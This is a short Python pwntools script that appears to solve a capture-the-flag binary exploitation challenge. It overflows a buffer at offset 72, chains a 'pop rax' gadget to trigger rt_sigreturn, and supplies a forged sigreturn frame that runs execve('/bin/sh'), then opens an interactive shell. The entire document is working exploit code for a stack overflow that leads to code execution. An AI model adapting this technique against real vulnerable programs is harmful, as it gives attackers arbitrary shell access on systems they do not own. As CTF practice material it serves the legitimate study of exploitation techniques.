
from pwn import *

# Setup
context.clear(arch='amd64', os='linux')

elf = ELF('./chall', checksec=False)
p = process(elf.path)

# Addresses (from your disassembly)
SYSCALL_RET = 0x401156
POP_RAX_RET  = 0x401159
BINSH        = 0x402020

OFFSET = 72

# Build amd64 sigreturn frame
frame = SigreturnFrame()
frame.rax = 59             # execve
frame.rdi = BINSH          # "/bin/sh"
frame.rsi = 0              # argv
frame.rdx = 0              # envp
frame.rip = SYSCALL_RET    # syscall; ret

log.info(f"Architecture: {context.arch}")
log.info(f"Sigreturn frame size: {len(bytes(frame))}")

# First stage: invoke rt_sigreturn
payload = flat(
    b'A' * OFFSET,
    POP_RAX_RET,
    15,                     # rt_sigreturn
    SYSCALL_RET,
    bytes(frame)
)

log.info(f"Payload size: {len(payload)}")

p.send(payload)
p.interactive()

